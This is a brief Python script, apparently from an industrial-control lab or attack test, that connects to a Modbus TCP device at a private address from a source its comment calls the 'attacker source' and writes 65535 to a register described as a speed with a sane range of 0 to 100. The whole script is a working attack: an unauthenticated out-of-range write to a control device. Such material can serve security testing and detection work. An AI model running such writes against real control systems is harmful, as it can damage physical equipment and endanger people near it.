from pymodbus.client import ModbusTcpClient

client = ModbusTcpClient(
    "10.149.245.204",
    port=502,
    source_address=("10.149.245.250", 0),   # same attacker source as (a)
)
client.connect()

result = client.write_register(0, 65535)   # speed 65535; sane range is 0-100
print("error?", result.isError())

client.close()